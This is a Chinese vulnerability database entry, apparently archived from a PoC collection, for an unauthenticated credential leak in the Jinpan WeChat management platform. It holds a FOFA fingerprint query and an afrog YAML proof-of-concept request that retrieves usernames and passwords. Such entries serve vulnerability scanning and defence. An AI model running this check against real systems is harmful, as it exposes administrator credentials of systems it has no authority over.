---
title: 'jinpan-weichatcfg-disclosure: 金盘微信管理平台 getsysteminfo信息泄露'
cve: ''
severity: 高危
type: ''
vendor: 腾讯
product: jinpanweichatcfg
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinpan-weichatcfg-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/1oWLxkAhWkSIuZILygTk1fa9eTCtZilq6NHp2-ez_BVOG6k5T0g7l0ZHsrSRKF77KLs1QkOv6iQz6Dnd0iOvPDBQSHXKvfevwrGmfi5YN7M_smenl6-6Teu19ctadOiVbhtiIDfJvlRnC5Y
references:
- https://zhuanlan.zhihu.com/p/659586832
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%87%91%E7%9B%98-%E5%BE%AE%E4%BF%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-getsysteminfo-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E7%9B%98/%E9%87%91%E7%9B%98%20%E5%BE%AE%E4%BF%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20getsysteminfo%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/vuldb/detail/a6ade7de-6dd1-4a85-9bec-8a5ef7130c39
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/Threekiii/Awesome-POC
- https://github.com/ibaiw/2023Hvv
---

# jinpan-weichatcfg-disclosure: 金盘微信管理平台 getsysteminfo信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1oWLxkAhWkSIuZILygTk1fa9eTCtZilq6NHp2-ez_BVOG6k5T0g7l0ZHsrSRKF77KLs1QkOv6iQz6Dnd0iOvPDBQSHXKvfevwrGmfi5YN7M_smenl6-6Teu19ctadOiVbhtiIDfJvlRnC5Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinpanweichatcfg
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: icon_hash="116323821" && title=="微信管理后台"

## PoC

```yaml
id: jinpan-weichatcfg-disclosure

info:
  name: 金盘微信管理平台 getsysteminfo信息泄露
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: icon_hash="116323821" && title=="微信管理后台"
  tags: nsfocus,fileupload
  created: 2023/09/03

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: GET
      path: /admin/weichatcfg/getsysteminfo
    expression: response.status == 200 && response.body.bcontains(b'"id":1,') && response.body.bcontains(b'"username":') && response.body.bcontains(b'"password":')
expression: r0()
```

独立文件：[`pocs/2025/2025_jinpan-weichatcfg-disclosure-金盘微信管理平台-getsysteminfo信息泄露.yaml`](../../pocs/2025/2025_jinpan-weichatcfg-disclosure-金盘微信管理平台-getsysteminfo信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinpan-weichatcfg-disclosure.yaml
- https://zhuanlan.zhihu.com/p/659586832
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%87%91%E7%9B%98-%E5%BE%AE%E4%BF%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-getsysteminfo-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E7%9B%98/%E9%87%91%E7%9B%98%20%E5%BE%AE%E4%BF%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20getsysteminfo%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/vuldb/detail/a6ade7de-6dd1-4a85-9bec-8a5ef7130c39
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/Threekiii/Awesome-POC
- https://github.com/ibaiw/2023Hvv
